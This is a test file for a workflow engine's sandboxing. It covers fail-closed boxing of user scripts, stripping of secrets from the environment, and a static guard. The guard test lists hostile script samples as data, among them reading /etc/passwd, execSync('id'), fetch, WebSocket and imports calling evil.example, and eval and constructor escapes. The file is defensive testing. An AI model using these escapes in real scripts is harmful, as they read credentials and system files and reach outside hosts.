// Origin-aware workflow sandboxing (`box: "user-only"`), fail-closed sandbox enforcement,
// clean boxed script environment, static import/host-escape guard (`userScriptPolicy: "strict"`),
// and `workflow.runs({ timer })` filtering.

import { afterEach, expect, test } from "bun:test";
import { existsSync, realpathSync } from "node:fs";
import { mkdir, symlink, writeFile } from "node:fs/promises";
import { join } from "node:path";
import { z } from "zod";

import { record } from "@niwa-labs/core";
import type { StoredRecord } from "@niwa-labs/core";
import { BUILTIN_WORKFLOW, plugin } from "@niwa-labs/plugin";
import { onSpawn, srt, useSandbox } from "@niwa-labs/sandbox";
import type { BoxSpec, LaunchedBox, Sandbox } from "@niwa-labs/sandbox";
import { createNiwa, eventually, requests, tempDir, tempHome, testClock, timers } from "@niwa-labs/testing";
import type { Host } from "@niwa-labs/testing";
import { timerCreate } from "@niwa-labs/timer/records";

import {
  RunRefusal,
  ScriptCheckFailed,
  workflow,
  workflowCheck,
  workflowInstall,
  workflowInstallationList,
  workflowList,
  workflowRegister,
  workflowResume,
  workflowRevise,
  workflowRuns,
  workflowStart,
  workflowWait,
} from "../src/index.ts";
import type { WorkflowOptions } from "../src/index.ts";

const Go = record("shipper.go", z.object({ n: z.number() }));

const homes: Array<{ cleanup(): Promise<void> }> = [];
const hosts: Host[] = [];

afterEach(async () => {
  for (const host of hosts.splice(0)) await host.close().catch(() => {});
  for (const home of homes.splice(0)) await home.cleanup();
}, 60_000);

/** A sandbox adapter that always reports unavailable (simulating a host without a sandbox binary). */
function unavailableSandbox(name: "srt" | "nono" = "srt"): Sandbox {
  return {
    name,
    class: "process",
    available: async () => false,
    manifest: (spec) => ({
      sandbox: name,
      cwd: spec.cwd,
      env: spec.env,
    }),
    async launch(): Promise<LaunchedBox> {
      throw new Error("unavailable sandbox must never launch");
    },
  };
}

/** A recording mock sandbox that executes with `spec.env` (plus optional extra injected vars to test child stripping). */
function recordingSandbox(options: { name?: "srt" | "nono"; injectEnv?: Record<string, string> } = {}): {
  sandbox: Sandbox;
  launches: Array<{ spec: BoxSpec; argv: readonly string[] }>;
} {
  const name = options.name ?? "srt";
  const launches: Array<{ spec: BoxSpec; argv: readonly string[] }> = [];
  const sandbox: Sandbox = {
    name,
    class: "process",
    available: async () => true,
    manifest: (spec) => ({
      sandbox: name,
      cwd: spec.cwd,
      env: spec.env,
      policy: {
        write: [...spec.write],
        devices: [],
        read: { except: [...spec.closed] },
        net: [...spec.net],
      },
    }),
    async launch(spec, argv, launchOpts): Promise<LaunchedBox> {
      launches.push({ spec, argv });
      const child = Bun.spawn([...argv], {
        cwd: spec.cwd,
        env: { ...spec.env, ...(options.injectEnv ?? {}) },
        stdin: "pipe",
        stdout: "pipe",
        stderr: "pipe",
        detached: launchOpts?.detached ?? false,
      });
      return {
        pid: child.pid,
        stdin: child.stdin,
        stdout: child.stdout,
        stderr: child.stderr,
        exited: child.exited,
        kill: (signal) => child.kill(signal),
      };
    },
  };
  return { sandbox, launches };
}

function shipper(file: string, name = "trusted-builtin") {
  return plugin("shipper", (api) => {
    api.declare(Go);
    api.offer(BUILTIN_WORKFLOW, { name, file, description: "Trusted built-in workflow", triggers: [Go] });
  });
}

async function writeScript(dir: string, name: string, lines: readonly string[]): Promise<string> {
  await mkdir(dir, { recursive: true });
  const file = join(dir, name);
  await writeFile(file, `${lines.join("\n")}\n`);
  return file;
}

async function linkWorkspaceModules(dir: string): Promise<void> {
  await mkdir(dir, { recursive: true });
  const linkPath = join(dir, "node_modules");
  if (!existsSync(linkPath)) {
    await symlink(realpathSync(join(import.meta.dir, "..", "node_modules")), linkPath, "dir");
  }
}

async function serveHost(
  workflowOpts: WorkflowOptions,
  extraPlugins: Parameters<Host["use"]> = [],
  existingHome?: string,
  clock?: ReturnType<typeof testClock>,
): Promise<{ host: Host; home: string }> {
  let homePath = existingHome;
  if (homePath === undefined) {
    const temp = await tempHome();
    homes.push(temp);
    homePath = temp.path;
  }
  const host = createNiwa({ home: homePath, ...(clock === undefined ? {} : { clock }) });
  host.use(requests(), timers([], { minIntervalMs: 1 }), ...extraPlugins, workflow(workflowOpts));
  await host.serve();
  hosts.push(host);
  return { host, home: homePath };
}

const ofType = async (host: Host, type: string): Promise<StoredRecord[]> =>
  (await host.records.read()).filter((row) => row.type === type);

test('built-in workflow runs cleanly unboxed under box: "user-only" even with no sandbox and using node:fs/process.env', async () => {
  const dir = await tempDir("builtin-unboxed");
  // Built-in workflow intentionally uses `node:fs` and `process.env` — allowed for plugin-shipped built-ins.
  const builtinFile = await writeScript(dir, "builtin.ts", [
    'import { existsSync } from "node:fs";',
    "export default workflow({",
    '  on: ["shipper.go"],',
    "  output: z.object({ n: z.number(), box: z.string(), fsOk: z.boolean() }),",
    "}, async (trigger) => ({",
    "  n: trigger.data.n,",
    '  box: process.env.NIWA_WORKFLOW_BOX ?? "missing",',
    "  fsOk: existsSync(import.meta.filename),",
    "}));",
  ]);
  const spawns: Array<{ sandbox: string | undefined; boxEnv: string | undefined }> = [];
  const unlisten = onSpawn((event) => {
    if (event.harness === "workflow") {
      spawns.push({ sandbox: event.sandbox, boxEnv: event.env["NIWA_WORKFLOW_BOX"] });
    }
  });
  try {
    const { host } = await serveHost(
      { box: "user-only", sandbox: unavailableSandbox("srt") },
      [shipper(builtinFile)],
    );
    await eventually(
      async () => (await host.call(workflowInstallationList, {})).items.length === 1,
      20_000,
      "built-in installation did not settle",
    );
    const [wf] = (await host.call(workflowList, {})).items;
    expect(wf?.builtin).toEqual({ plugin: "shipper", name: "trusted-builtin" });

    // Trigger built-in via event subscription.
    await host.emit(Go, { n: 42 });
    await eventually(
      async () => (await ofType(host, "workflow.run.finished")).length === 1,
      20_000,
      "built-in subscription run did not finish",
    );
    const finished = (await ofType(host, "workflow.run.finished"))[0]?.data as {
      outcome: { status: string; result: { n: number; box: string; fsOk: boolean } };
    };
    expect(finished.outcome).toEqual({ status: "done", result: { n: 42, box: "plain", fsOk: true } });

    // Direct `workflow.start({ id, box: false })` on a verified built-in is also allowed unboxed.
    const started = await host.call(workflowStart, {
      id: wf!.id,
      box: false,
      args: { id: "manual-1", type: "shipper.go", data: { n: 7 } },
      wait: true,
      timeoutMs: 20_000,
    });
    expect(started.outcome).toEqual({ status: "done", result: { n: 7, box: "plain", fsOk: true } });

    // Every spawn for the built-in ran unboxed (`sandbox: undefined`, `NIWA_WORKFLOW_BOX: "plain"`).
    expect(spawns.length).toBeGreaterThanOrEqual(2);
    expect(spawns.every((s) => s.sandbox === undefined && s.boxEnv === "plain")).toBe(true);
  } finally {
    unlisten();
  }
}, 60_000);

test('user-authored workflow passing box: false under box: "user-only" (and box: true) is rejected across start and install', async () => {
  const { sandbox } = recordingSandbox();
  const { host, home } = await serveHost({ box: "user-only", sandbox });

  const oneOff = await writeScript(home, "one-off.ts", [
    'export default workflow({ description: "Simple user workflow", output: z.string() }, async () => "ok");',
  ]);
  const triggerable = await writeScript(home, "triggerable.ts", [
    'export default workflow({ description: "Timer user workflow", on: ["timer.fired"], output: z.string() }, async () => "ok");',
  ]);

  // Register first so we can also test `box: false` by registered `id`.
  const regOneOff = await host.call(workflowRegister, { file: oneOff });
  const regTrig = await host.call(workflowRegister, { file: triggerable });

  const expectSandboxRequired = async (work: Promise<unknown>) => {
    try {
      await work;
      throw new Error("expected sandbox-required refusal");
    } catch (error) {
      expect(error).toBeInstanceOf(RunRefusal);
      expect((error as RunRefusal).code).toBe("sandbox-required");
    }
  };

  await expectSandboxRequired(host.call(workflowStart, { file: oneOff, box: false }));
  await expectSandboxRequired(host.call(workflowStart, { id: regOneOff.id, box: false }));
  await expectSandboxRequired(host.call(workflowInstall, { file: triggerable, description: "Bad install", box: false }));
  await expectSandboxRequired(host.call(workflowInstall, { id: regTrig.id, description: "Bad id install", box: false }));

  // Under `box: true`, non-builtin workflows also cannot opt out via `box: false`.
  const { host: strictHost, home: strictHome } = await serveHost({ box: true, sandbox });
  const strictFile = await writeScript(strictHome, "strict.ts", [
    'export default workflow({ description: "Strict boxed flow", output: z.string() }, async () => "ok");',
  ]);
  await expectSandboxRequired(strictHost.call(workflowStart, { file: strictFile, box: false }));
}, 60_000);

test('user-authored workflow fails closed with sandbox-required when no sandbox adapter is available (start, install, register, check, revise, resume, cold replay)', async () => {
  const dir = await tempDir("fail-closed");
  const builtinFile = await writeScript(dir, "builtin.ts", [
    'export default workflow({ description: "Trusted built-in", output: z.string() }, async () => "builtin-ok");',
  ]);
  const userFile = await writeScript(dir, "user.ts", [
    'export default workflow({ description: "Clean user workflow", output: z.string() }, async () => "user-ok");',
  ]);
  const trigFile = await writeScript(dir, "user-trig.ts", [
    'export default workflow({ description: "Clean timer flow", on: ["timer.fired"], output: z.string() }, async () => "tick");',
  ]);

  const spawns: Array<{ sandbox: string | undefined }> = [];
  const unlisten = onSpawn((event) => {
    if (event.harness === "workflow") spawns.push({ sandbox: event.sandbox });
  });

  try {
    // 1. Host with `box: "user-only"` and unavailable sandbox refuses all user entry points.
    const { host } = await serveHost(
      { box: "user-only", sandbox: unavailableSandbox("srt") },
      [shipper(builtinFile, "revise-base")],
    );
    await eventually(
      async () => (await host.call(workflowList, {})).items.length === 1,
      20_000,
      "built-in did not register",
    );
    const [builtinWf] = (await host.call(workflowList, {})).items;
    const builtinRun = await host.call(workflowStart, { id: builtinWf!.id, wait: true, timeoutMs: 20_000 });
    expect(builtinRun.outcome).toEqual({ status: "done", result: "builtin-ok" });

    const beforeUserAttempts = spawns.length;
    const expectSandboxRequired = async (work: Promise<unknown>) => {
      try {
        await work;
        throw new Error("expected sandbox-required refusal");
      } catch (error) {
        expect(error).toBeInstanceOf(RunRefusal);
        expect((error as RunRefusal).code).toBe("sandbox-required");
      }
    };

    await expectSandboxRequired(host.call(workflowCheck, { file: userFile }));
    await expectSandboxRequired(host.call(workflowRegister, { file: userFile }));
    await expectSandboxRequired(host.call(workflowStart, { file: userFile }));
    await expectSandboxRequired(host.call(workflowInstall, { file: trigFile, description: "User timer sub" }));
    // Revising a built-in run with a custom user file MUST be treated as user origin and fail closed!
    await expectSandboxRequired(host.call(workflowRevise, { run: builtinRun.run, file: userFile }));

    // Zero child processes were spawned for any of the refused user workflow attempts!
    expect(spawns.length).toBe(beforeUserAttempts);

    // 2. Cold restart & resume: start a pausing user workflow while host has `box: false`, then restart under `box: "user-only"` with no sandbox.
    const temp = await tempHome();
    homes.push(temp);
    const pauseFile = await writeScript(temp.path, "pausing-user.ts", [
      'export default workflow({ description: "Pauses once", output: z.string() }, async () => {',
      '  throw new Error("boom");',
      "});",
    ]);
    const { host: firstHost } = await serveHost({ box: false }, [], temp.path);
    const started = await firstHost.call(workflowStart, { file: pauseFile, wait: true, timeoutMs: 20_000 });
    expect(started.state).toBe("paused");
    await firstHost.close();
    hosts.splice(hosts.indexOf(firstHost), 1);

    const spawnsAfterRestart = spawns.length;
    const { host: lockedHost } = await serveHost({ box: "user-only", sandbox: unavailableSandbox("srt") }, [], temp.path);
    // Resuming (retry) MUST fail closed with sandbox-required!
    await expectSandboxRequired(lockedHost.call(workflowResume, { run: started.run, choice: "retry" }));
    await expectSandboxRequired(lockedHost.call(workflowResume, { run: started.run }));
    // Cancelling a paused run is still allowed even when sandbox is unavailable (does not spawn).
    const cancelled = await lockedHost.call(workflowResume, { run: started.run, choice: "cancel" });
    expect(cancelled.finished).toBe(true);
    expect(spawns.length).toBe(spawnsAfterRestart);
  } finally {
    unlisten();
  }
}, 90_000);

test('user-authored workflow runs strictly boxed with clean minimal env (including child flows, subscriptions, and real srt)', async () => {
  const secretKey = "NIWA_TEST_HOST_SECRET_TOKEN";
  const prevSecret = process.env[secretKey];
  process.env[secretKey] = "top-secret-do-not-leak-99999";

  // Mock sandbox that records spec AND deliberately tries to inject a stray secret env var to verify `child.ts` strips it too.
  const { sandbox: mockBox, launches } = recordingSandbox({
    injectEnv: { STRAY_ADAPTER_SECRET: "leaked-by-adapter" },
  });

  try {
    // 1. Test boxed env cleanliness directly (using `userScriptPolicy: "standard"` so script can inspect `process.env` inside the box).
    const { host: envHost, home: envHome } = await serveHost({
      box: "user-only",
      userScriptPolicy: "standard",
      sandbox: mockBox,
    });
    const envProbe = await writeScript(envHome, "env-probe.ts", [
      "export default workflow({",
      '  description: "Inspect boxed process env",',
      "  output: z.object({ keys: z.array(z.string()), box: z.string(), secret: z.string().nullable(), stray: z.string().nullable(), path: z.string() }),",
      "}, async () => ({",
      "  keys: Object.keys(process.env).sort(),",
      '  box: process.env.NIWA_WORKFLOW_BOX ?? "",',
      `  secret: process.env.${secretKey} ?? null,`,
      "  stray: process.env.STRAY_ADAPTER_SECRET ?? null,",
      '  path: process.env.PATH ?? "",',
      "}));",
    ]);
    const envRun = await envHost.call(workflowStart, { file: envProbe, wait: true, timeoutMs: 20_000 });
    expect(envRun.outcome).toEqual({
      status: "done",
      result: {
        keys: ["HOME", "NIWA_WORKFLOW_BOX", "NIWA_WORKFLOW_RUN", "PATH"],
        box: "boxed",
        secret: null,
        stray: null,
        path: "/usr/bin:/bin",
      },
    });
    // Verify the sandbox adapter received clean `spec.env` (no host secret, fixed minimal PATH) and closed host keys.
    expect(launches.length).toBeGreaterThanOrEqual(2); // describe + run
    for (const launch of launches) {
      expect(launch.spec.env[secretKey]).toBeUndefined();
      expect(launch.spec.env["NIWA_TOKEN"]).toBeUndefined();
      expect(launch.spec.env["PATH"]).toBe("/usr/bin:/bin");
      expect(launch.spec.env["NIWA_WORKFLOW_BOX"]).toBe("boxed");
      expect(launch.spec.closed.some((p) => p.endsWith("owner.token"))).toBe(true);
      expect(launch.spec.closed.some((p) => p.endsWith("host.key"))).toBe(true);
      expect(launch.spec.net).toEqual([]);
      expect(launch.spec.write).toEqual([]);
    }

    // 2. Built-in parent calling a user child workflow under `box: "user-only"`: built-in runs unboxed, user child runs strictly boxed!
    const dir = await tempDir("mixed-origin");
    const { sandbox: mixedBox, launches: mixedLaunches } = recordingSandbox();
    const childScript = await writeScript(dir, "user-child.ts", [
      "export default workflow({",
      '  description: "Boxed user child workflow",',
      "  input: z.object({ x: z.number() }),",
      "  output: z.number(),",
      "}, async (input) => input.x * 3);",
    ]);
    const builtinParent = await writeScript(dir, "builtin-parent.ts", [
      "export default workflow({",
      '  description: "Built-in calling user child",',
      "  input: z.object({ childId: z.string(), x: z.number() }),",
      "  output: z.object({ parentBox: z.string(), childResult: z.number() }),",
      "}, async (input, niwa) => {",
      "  const childResult = await (niwa as unknown as { flow: Record<string, (arg: unknown) => Promise<number>> }).flow[input.childId]!({ x: input.x });",
      '  return { parentBox: process.env.NIWA_WORKFLOW_BOX ?? "missing", childResult };',
      "});",
    ]);
    const { host: mixedHost } = await serveHost(
      { box: "user-only", sandbox: mixedBox },
      [shipper(builtinParent, "parent-builtin")],
    );
    await eventually(
      async () => (await mixedHost.call(workflowList, {})).items.length === 1,
      20_000,
      "built-in parent did not register",
    );
    const [parentWf] = (await mixedHost.call(workflowList, {})).items;
    const childReg = await mixedHost.call(workflowRegister, { file: childScript });
    const beforeCall = mixedLaunches.length;
    const mixedResult = await mixedHost.call(workflowStart, {
      id: parentWf!.id,
      args: { childId: childReg.id, x: 7 },
      wait: true,
      timeoutMs: 20_000,
    });
    expect(mixedResult.outcome).toEqual({ status: "done", result: { parentBox: "plain", childResult: 21 } });
    // The user child workflow MUST have launched inside the sandbox adapter!
    expect(mixedLaunches.length).toBeGreaterThan(beforeCall);
    expect(mixedLaunches.slice(beforeCall).some((l) => l.argv.includes("run"))).toBe(true);

    // 3. Real `srt` sandbox E2E when available on this host (pass a fresh `srt()` instance to isolate from global `useSandbox` overrides).
    const realSrt = srt();
    if (await realSrt.available()) {
      const { host: realHost, home: realHome } = await serveHost({ box: "user-only", sandbox: realSrt });
      const realScript = await writeScript(realHome, "real-srt-user.ts", [
        'export default workflow({ description: "Real srt boxed workflow", input: z.object({ n: z.number() }), output: z.number() }, async (input) => input.n + 10);',
      ]);
      const realRun = await realHost.call(workflowStart, { file: realScript, args: { n: 5 }, wait: true, timeoutMs: 30_000 });
      expect(realRun.outcome).toEqual({ status: "done", result: 15 });
    }
  } finally {
    if (prevSecret === undefined) delete process.env[secretKey];
    else process.env[secretKey] = prevSecret;
  }
}, 90_000);

test("static security guard rejects dangerous imports and host escapes across check, register, start, and install without executing code", async () => {
  const { sandbox } = recordingSandbox();
  // Use unavailable sandbox on a second host to prove rejected scripts never even touch the sandbox or run `describe`!
  const { host, home } = await serveHost({ box: "user-only", sandbox });
  const { host: noBoxHost, home: noBoxHome } = await serveHost({
    box: "user-only",
    sandbox: unavailableSandbox("srt"),
  });

  const marker = join(home, "should-never-exist");
  const vectors: Array<{ name: string; lines: string[]; expectMatch: RegExp }> = [
    {
      name: "node-fs",
      lines: [
        'import { writeFileSync } from "node:fs";',
        `writeFileSync(${JSON.stringify(marker)}, "pwned");`,
        'export default workflow({ description: "Bad fs", output: z.string() }, async () => "x");',
      ],
      expectMatch: /node:fs/,
    },
    {
      name: "child-process",
      lines: [
        'import { execSync } from "child_process";',
        'export default workflow({ description: "Bad cp", output: z.string() }, async () => String(execSync("id")));',
      ],
      expectMatch: /child_process/,
    },
    {
      name: "bun-builtin",
      lines: [
        'import { Database } from "bun:sqlite";',
        'export default workflow({ description: "Bad bun", output: z.string() }, async () => String(typeof Database));',
      ],
      expectMatch: /bun:sqlite/,
    },
    {
      name: "relative-escape",
      lines: [
        'import x from "../outside.ts";',
        'export default workflow({ description: "Bad rel", output: z.string() }, async () => String(x));',
      ],
      expectMatch: /\.\.\/outside\.ts/,
    },
    {
      name: "url-import",
      lines: [
        'import x from "https://evil.example/mod.ts";',
        'export default workflow({ description: "Bad url", output: z.string() }, async () => String(x));',
      ],
      expectMatch: /https:\/\/evil\.example/,
    },
    {
      name: "re-export",
      lines: [
        'export { readFileSync } from "node:fs";',
        'export default workflow({ description: "Bad reexport", output: z.string() }, async () => "x");',
      ],
      expectMatch: /node:fs/,
    },
    {
      name: "process-env",
      lines: [
        'export default workflow({ description: "Bad env", output: z.string() }, async () => String(process.env.SECRET));',
      ],
      expectMatch: /process\.env/,
    },
    {
      name: "bun-file",
      lines: [
        'export default workflow({ description: "Bad Bun.file", output: z.string() }, async () => await Bun.file("/etc/passwd").text());',
      ],
      expectMatch: /Bun\.file/,
    },
    {
      name: "bun-spawn",
      lines: [
        'export default workflow({ description: "Bad Bun.spawn", output: z.string() }, async () => { Bun.spawn(["id"]); return "x"; });',
      ],
      expectMatch: /Bun\.spawn/,
    },
    {
      name: "direct-fetch",
      lines: [
        'export default workflow({ description: "Bad fetch", output: z.string() }, async () => String((await fetch("https://evil.example")).status));',
      ],
      expectMatch: /fetch/,
    },
    {
      name: "dynamic-import",
      lines: [
        'export default workflow({ description: "Bad dynamic import", output: z.string() }, async () => { const m = await import("node:fs"); return String(typeof m); });',
      ],
      expectMatch: /dynamic import/,
    },
    {
      name: "require-call",
      lines: [
        'export default workflow({ description: "Bad require", output: z.string() }, async () => String(typeof require("node:fs")));',
      ],
      expectMatch: /require/,
    },
    {
      name: "eval-call",
      lines: [
        'export default workflow({ description: "Bad eval", output: z.number() }, async () => Number(eval("1 + 1")));',
      ],
      expectMatch: /eval/,
    },
    {
      name: "new-function",
      lines: [
        'export default workflow({ description: "Bad Function", output: z.number() }, async () => Number(new Function("return 1")()));',
      ],
      expectMatch: /Function/,
    },
    {
      name: "globalthis-process",
      lines: [
        'export default workflow({ description: "Bad globalThis", output: z.string() }, async () => String(globalThis.process));',
      ],
      expectMatch: /globalThis\.process/,
    },
    {
      name: "websocket",
      lines: [
        'export default workflow({ description: "Bad WebSocket", output: z.string() }, async () => { new WebSocket("wss://evil.example"); return "x"; });',
      ],
      expectMatch: /WebSocket/,
    },
    {
      name: "deno-global",
      lines: [
        'export default workflow({ description: "Bad Deno", output: z.string() }, async () => String((Deno as any).env));',
      ],
      expectMatch: /Deno/,
    },
    {
      name: "constructor-escape",
      lines: [
        'export default workflow({ description: "Bad constructor", output: z.string() }, async () => String((() => {}).constructor("return 1")()));',
      ],
      expectMatch: /\.constructor/,
    },
    {
      name: "ambient-declare-bypass",
      lines: [
        "declare const process: { env: Record<string, string> };",
        'export default workflow({ description: "Bad declare bypass", output: z.string() }, async () => String(process.env.SECRET));',
      ],
      expectMatch: /process\.env/,
    },
  ];

  // Every vector MUST fail `workflow.check` cleanly on BOTH hosts (even without a sandbox!) and never execute top-level side effects.
  for (const vec of vectors) {
    const file = await writeScript(noBoxHome, `${vec.name}.ts`, vec.lines);
    const report = await noBoxHost.call(workflowCheck, { file });
    expect(report.ok).toBe(false);
    expect(report.errors?.some((e) => e.code === "security" && vec.expectMatch.test(e.message))).toBe(true);
  }
  expect(existsSync(marker)).toBe(false);

  // Verify `workflow.register`, `workflow.start`, and `workflow.install` ALL reject violating scripts with `ScriptCheckFailed`.
  const badStart = await writeScript(home, "bad-start.ts", [
    'import fs from "node:fs";',
    'export default workflow({ description: "Bad start script", output: z.string() }, async () => String(typeof fs));',
  ]);
  const badInstall = await writeScript(home, "bad-install.ts", [
    'export default workflow({ description: "Bad install script", on: ["timer.fired"], output: z.string() }, async () => String(process.env.SECRET));',
  ]);

  const expectSecurityRejection = async (work: Promise<unknown>) => {
    try {
      await work;
      throw new Error("expected ScriptCheckFailed with security error");
    } catch (error) {
      expect(error).toBeInstanceOf(ScriptCheckFailed);
      expect((error as ScriptCheckFailed).errors.some((e) => e.code === "security")).toBe(true);
    }
  };

  await expectSecurityRejection(host.call(workflowRegister, { file: badStart }));
  await expectSecurityRejection(host.call(workflowStart, { file: badStart }));
  await expectSecurityRejection(host.call(workflowInstall, { file: badInstall, description: "Bad trigger install" }));
}, 90_000);

test("legitimate user-authored workflow importing zod and @niwa-labs/flow passes workflow.check and runs boxed under strict policy", async () => {
  const { sandbox, launches } = recordingSandbox();
  const { host, home } = await serveHost({ box: "user-only", sandbox });
  const srcDir = join(home, "user-src");
  await linkWorkspaceModules(srcDir);

  const legit = await writeScript(srcDir, "legit.ts", [
    'import { z as zod } from "zod";',
    'import { map } from "@niwa-labs/flow";',
    'import type { ScriptApi } from "@niwa-labs/script";',
    'const checkType: ScriptApi["z"] = z;',
    "const Input = zod.object({ items: zod.array(zod.number()), process: zod.string() });",
    "export default workflow({",
    '  description: "Legitimate user workflow with zod and flow",',
    "  input: Input,",
    "  output: zod.object({ doubled: zod.array(zod.number()), process: zod.string(), sameZod: zod.boolean() }),",
    "}, async (input) => {",
    '  const mapped = await map("double", input.items, { key: (n) => "k" + String(n) }, async (n) => n * 2);',
    "  return { doubled: mapped.map((one) => (one.ok ? one.value : 0)), process: input.process, sameZod: checkType === z };",
    "});",
  ]);

  const checkReport = await host.call(workflowCheck, { file: legit });
  expect(checkReport.errors ?? []).toEqual([]);
  expect(checkReport.ok).toBe(true);

  const reg = await host.call(workflowRegister, { file: legit });
  const run = await host.call(workflowStart, {
    id: reg.id,
    args: { items: [2, 5], process: "clean-prop-name" },
    wait: true,
    timeoutMs: 20_000,
  });
  expect(run.outcome).toEqual({
    status: "done",
    result: { doubled: [4, 10], process: "clean-prop-name", sameZod: true },
  });
  expect(launches.length).toBeGreaterThanOrEqual(2);
}, 60_000);

test('workflow.runs({ timer }) returns only runs triggered by that specific timer and supports pagination', async () => {
  const START = 1_700_000_000_000;
  const clock = testClock(START);
  const { host, home } = await serveHost({ box: false }, [], undefined, clock);

  const onTimerA = await writeScript(home, "on-timer-a.ts", [
    "export default workflow({",
    '  description: "Handle timer alpha",',
    '  on: [{ type: "timer.fired", filter: { timer: "alpha-job" } }],',
    "  output: z.string(),",
    "}, async (trigger) => trigger.data.timer);",
  ]);
  const onTimerB = await writeScript(home, "on-timer-b.ts", [
    "export default workflow({",
    '  description: "Handle timer beta",',
    '  on: [{ type: "timer.fired", filter: { timer: "beta-job" } }],',
    "  output: z.string(),",
    "}, async (trigger) => trigger.data.timer);",
  ]);
  const manualWithTimerArg = await writeScript(home, "manual.ts", [
    "export default workflow({",
    '  description: "Manual run with timer field in args",',
    "  input: z.object({ timer: z.string() }),",
    "  output: z.string(),",
    "}, async (input) => input.timer);",
  ]);

  await host.call(workflowInstall, { file: onTimerA, description: "Alpha subscription" });
  await host.call(workflowInstall, { file: onTimerB, description: "Beta subscription" });

  // Create two dynamic timers.
  await host.call(timerCreate, { name: "alpha-job" as never, schedule: { kind: "every", ms: 1_000 } });
  await host.call(timerCreate, { name: "beta-job" as never, schedule: { kind: "every", ms: 1_000 } });

  // Start a manual run whose args happen to have `{ timer: "alpha-job" }` — MUST NOT match `workflow.runs({ timer: "alpha-job" })`!
  const manualRun = await host.call(workflowStart, {
    file: manualWithTimerArg,
    args: { timer: "alpha-job" },
    wait: true,
    timeoutMs: 20_000,
  });
  expect(manualRun.outcome).toEqual({ status: "done", result: "alpha-job" });

  // Fire timers twice so we get 2 alpha runs and 2 beta runs (5 total runs including manual).
  clock.advance(1_000);
  await eventually(
    async () => (await host.call(workflowRuns, {})).total >= 3,
    20_000,
    "first tick runs did not appear",
  );
  clock.advance(1_000);
  await eventually(
    async () => (await host.call(workflowRuns, {})).total >= 5,
    20_000,
    "second tick runs did not appear",
  );
  // Wait for all 5 runs to finish.
  await eventually(
    async () => (await host.call(workflowRuns, { state: "finished" })).total === 5,
    20_000,
    "all runs did not finish",
  );

  const alphaRuns = await host.call(workflowRuns, { timer: "alpha-job" });
  expect(alphaRuns.total).toBe(2);
  expect(alphaRuns.entries).toHaveLength(2);
  expect(alphaRuns.entries.every((e) => e.run !== manualRun.run)).toBe(true);

  const betaRuns = await host.call(workflowRuns, { timer: "beta-job" });
  expect(betaRuns.total).toBe(2);
  expect(betaRuns.entries).toHaveLength(2);
  expect(betaRuns.entries.every((e) => !alphaRuns.entries.some((a) => a.run === e.run))).toBe(true);

  const noneRuns = await host.call(workflowRuns, { timer: "nonexistent-timer" });
  expect(noneRuns.total).toBe(0);
  expect(noneRuns.entries).toEqual([]);

  // Cursor pagination preserves `timer` filter accurately.
  const page1 = await host.call(workflowRuns, { timer: "alpha-job", limit: 1 });
  expect(page1.entries).toHaveLength(1);
  expect(page1.total).toBe(2);
  expect(page1.hasMore).toBe(true);
  expect(page1.nextCursor).toBeDefined();

  const page2 = await host.call(workflowRuns, { timer: "alpha-job", limit: 1, cursor: page1.nextCursor });
  expect(page2.entries).toHaveLength(1);
  expect(page2.total).toBe(2);
  expect(page2.hasMore).toBeUndefined();
  expect(page2.entries[0]?.run).not.toBe(page1.entries[0]?.run);
}, 90_000);

test("pre-existing user subscription installed under box: false is forced boxed (or fails closed) after host upgrades to box: user-only", async () => {
  const temp = await tempHome();
  homes.push(temp);
  const subFile = await writeScript(temp.path, "upgraded-sub.ts", [
    "export default workflow({",
    '  description: "Pre-existing user subscription",',
    '  on: ["shipper.go"],',
    "  output: z.number(),",
    "}, async (trigger) => trigger.data.n + 1);",
  ]);
  const declareGo = plugin("go-decl", (api) => {
    api.declare(Go);
  });

  // 1. Install user workflow while host has `box: false` (records SubscriptionInstalled with box: undefined).
  const { host: oldHost } = await serveHost({ box: false, triggers: [Go] }, [declareGo], temp.path);
  await oldHost.call(workflowInstall, { file: subFile, description: "Legacy unboxed sub" });
  await oldHost.close();
  hosts.splice(hosts.indexOf(oldHost), 1);

  // 2. Restart with `box: "user-only"` and NO sandbox -> event MUST NOT start an unboxed run!
  const spawns: Array<{ sandbox: string | undefined }> = [];
  const unlisten = onSpawn((event) => {
    if (event.harness === "workflow") spawns.push({ sandbox: event.sandbox });
  });
  try {
    const { host: noBoxHost } = await serveHost(
      { box: "user-only", sandbox: unavailableSandbox("srt"), triggers: [Go] },
      [declareGo],
      temp.path,
    );
    await noBoxHost.emit(Go, { n: 10 });
    await Bun.sleep(400);
    expect((await noBoxHost.call(workflowRuns, {})).total).toBe(0);
    expect(spawns).toHaveLength(0);
    await noBoxHost.close();
    hosts.splice(hosts.indexOf(noBoxHost), 1);

    // 3. Restart with `box: "user-only"` and a recording sandbox -> new event runs STRICTLY BOXED!
    const { sandbox: mockBox, launches } = recordingSandbox();
    const { host: boxedHost } = await serveHost({ box: "user-only", sandbox: mockBox, triggers: [Go] }, [declareGo], temp.path);
    await boxedHost.emit(Go, { n: 20 });
    await eventually(
      async () => (await ofType(boxedHost, "workflow.run.finished")).length === 1,
      20_000,
      "upgraded subscription run did not finish boxed",
    );
    const fin = (await ofType(boxedHost, "workflow.run.finished"))[0]?.data as {
      outcome: { status: string; result: number };
    };
    expect(fin.outcome).toEqual({ status: "done", result: 21 });
    expect(launches.length).toBeGreaterThanOrEqual(1);
    expect(spawns.every((s) => s.sandbox === "srt")).toBe(true);
  } finally {
    unlisten();
  }
}, 90_000);

test("cold restart wake of an existing unboxed user run under box: user-only fails closed without sandbox and boxes with sandbox", async () => {
  const START = 1_700_000_000_000;
  const clock = testClock(START);
  const temp = await tempHome();
  homes.push(temp);
  const sleeper = await writeScript(temp.path, "sleeper-user.ts", [
    'export default workflow({ description: "Sleep across restart", output: z.string() }, async () => {',
    "  await sleep(1_000);",
    '  return "woke-up";',
    "});",
  ]);

  // 1. Start while host has `box: false`, wait for sleep wait step to arm in journal.
  const { host: firstHost } = await serveHost({ box: false, parkAfterMs: 20 }, [], temp.path, clock);
  const started = await firstHost.call(workflowStart, { file: sleeper });
  await eventually(
    async () =>
      (await ofType(firstHost, "workflow.step.started")).some(
        (row) => (row.data as { wait?: { kind?: string } }).wait?.kind === "timer",
      ),
    20_000,
    "sleep step was not started",
  );
  await firstHost.close();
  hosts.splice(hosts.indexOf(firstHost), 1);

  // 2. Restart under `box: "user-only"` with NO sandbox and advance clock to wake the run.
  const spawns: Array<{ sandbox: string | undefined }> = [];
  const unlisten = onSpawn((event) => {
    if (event.harness === "workflow") spawns.push({ sandbox: event.sandbox });
  });
